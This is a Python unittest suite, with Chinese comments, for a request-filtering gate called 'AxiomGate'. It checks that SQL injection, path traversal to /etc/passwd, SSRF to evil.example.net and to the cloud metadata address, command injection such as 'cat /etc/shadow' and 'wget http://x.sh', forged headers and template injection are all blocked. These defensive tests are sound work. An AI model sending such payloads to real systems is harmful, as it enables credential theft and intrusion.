"""AxiomGate · SC-01~09 规格确认测试套件（unittest，无第三方依赖）
运行: python3 -m unittest discover -s tests -v
"""
import unittest

from axiomgate import AxiomGate, Request, Admission, DecisionStatus
from axiomgate.security import RedTeam
from axiomgate.approval import ApprovalFlow


def benign(action="dispatch", **kw):
    return Request(action=action, payload={"order": "A-1024", "qty": 2},
                   headers={"signature": "sig-ok"}, target="shop.example.com", **kw)


class SC01SingleEntry(unittest.TestCase):
    """SC-01 一次决策入口贯穿全部请求"""

    def test_all_requests_funnel_through_one_entry(self):
        gate = AxiomGate()
        kinds = [benign("read"), benign("dispatch"), benign("report"),
                 Request(action="bogus", payload={}),
                 Request(action="read", payload={"q": "' or 1=1--"})]
        for r in kinds:
            gate.admit(r)
        self.assertEqual(gate.entry_calls, len(kinds))
        self.assertEqual(gate.entry_calls, 5)


class SC02Admitted(unittest.TestCase):
    """SC-02 正常请求 ADMITTED"""

    def test_benign_admitted(self):
        d = AxiomGate().admit(benign())
        self.assertEqual(d.status, DecisionStatus.ADMITTED)


class SC03SOPReject(unittest.TestCase):
    """SC-03 非法 Schema 被 SOP REJECTED"""

    def test_bad_schema(self):
        d = AxiomGate().admit(Request(action="teleport", payload={}))
        self.assertEqual(d.status, DecisionStatus.REJECTED)
        self.assertIn("SOP-SCHEMA", d.sop_fail)


class SC04RT01Injection(unittest.TestCase):
    """SC-04 注入攻击 BLOCKED（RT-01）"""

    def test_sql_injection_blocked(self):
        d = AxiomGate().admit(Request(action="read", payload={"q": "1' or '1'='1' --"}))
        self.assertEqual(d.status, DecisionStatus.BLOCKED)
        self.assertIn("RT-01", [v[0] for v in d.vectors])


class SC05RT02Traversal(unittest.TestCase):
    """SC-05 路径穿越 BLOCKED（RT-02）"""

    def test_traversal_blocked(self):
        d = AxiomGate().admit(Request(action="read", payload={"file": "../../etc/passwd"}))
        self.assertEqual(d.status, DecisionStatus.BLOCKED)
        self.assertIn("RT-02", [v[0] for v in d.vectors])


class SC06RT03SSRF(unittest.TestCase):
    """SC-06 SSRF 白名单外拉取 BLOCKED（RT-03）"""

    def test_ssrf_blocked(self):
        d = AxiomGate().admit(Request(action="dispatch",
                                      payload={"url": "https://evil.example.net/x"}))
        self.assertEqual(d.status, DecisionStatus.BLOCKED)
        self.assertIn("RT-03", [v[0] for v in d.vectors])


class SC07RT04CMDi(unittest.TestCase):
    """SC-07 命令注入 BLOCKED（RT-04）"""

    def test_cmd_blocked(self):
        d = AxiomGate().admit(Request(action="dispatch", payload={"cmd": "cat /etc/shadow; ls"}))
        self.assertEqual(d.status, DecisionStatus.BLOCKED)
        self.assertIn("RT-04", [v[0] for v in d.vectors])


class SC08ApprovalLoop(unittest.TestCase):
    """SC-08 审批闭环: PENDING -> CONSUMED -> EXECUTED"""

    def test_full_loop(self):
        gate = AxiomGate()
        d = gate.admit(Request(action="deploy", payload={"ver": "2.0"},
                               headers={"signature": "sig-ok"}))
        self.assertEqual(d.status, DecisionStatus.PENDING)
        t = gate.approval.get(d.ticket_id)
        self.assertEqual(t.state.value, "PENDING")
        gate.approval.consume(d.ticket_id, approver="lead-lin")
        self.assertEqual(gate.approval.get(d.ticket_id).state.value, "CONSUMED")
        gate.approval.execute(d.ticket_id)
        t2 = gate.approval.get(d.ticket_id)
        self.assertEqual(t2.state.value, "EXECUTED")
        self.assertTrue(ApprovalFlow.is_closed_loop(t2))


class SC09AdmissionToggle(unittest.TestCase):
    """SC-09 dispatch_admission 闸门语义"""

    def test_open_admits_closed_blocks(self):
        gate = AxiomGate()
        self.assertEqual(gate.admit(benign("dispatch")).status, DecisionStatus.ADMITTED)
        gate.dispatch_admission = Admission.CLOSED
        d = gate.admit(benign("dispatch"))
        self.assertEqual(d.status, DecisionStatus.BLOCKED)
        self.assertIn("CLOSED", d.reason)


class RedTeamSuite(unittest.TestCase):
    """红队 9/9 全拦截"""

    def _cases(self):
        rt = RedTeam()
        return [
            ("RT-01", {"q": "union select 1,2--"}, {}, ""),
            ("RT-02", {"file": "/var/../etc/hosts"}, {}, ""),
            ("RT-03", {"url": "https://169.254.169.254/latest/meta-data/"}, {}, ""),
            ("RT-04", {"cmd": "wget http://x.sh"}, {}, ""),
            ("RT-05", {"a": 1}, {"x-authenticated": "true", "signature": "forged"}, ""),
            ("RT-06", {"role": "admin"}, {"signature": "sig-ok"}, ""),
            ("RT-07", {"note": "call 13800138000 or 6222020202020202"}, {}, ""),
            ("RT-08", {"depth": 999}, {}, ""),
            ("RT-09", {"tpl": "{{7*7}}"}, {}, ""),
        ]

    def test_all_nine_vectors_blocked(self):
        gate = AxiomGate()
        results = {}
        for vid, payload, headers, target in self._cases():
            d = gate.admit(Request(action="read", payload=payload, headers=headers,
                                   target=target, subject=f"rt-{vid}"))
            blocked_ids = [v[0] for v in d.vectors]
            results[vid] = (d.status, blocked_ids)
        bad = {k: v for k, v in results.items() if v[0] != DecisionStatus.BLOCKED
               or k not in v[1]}
        self.assertEqual(bad, {}, f"漏拦: {bad}")
        self.assertEqual(len(results), 9)


if __name__ == "__main__":
    unittest.main(verbosity=2)
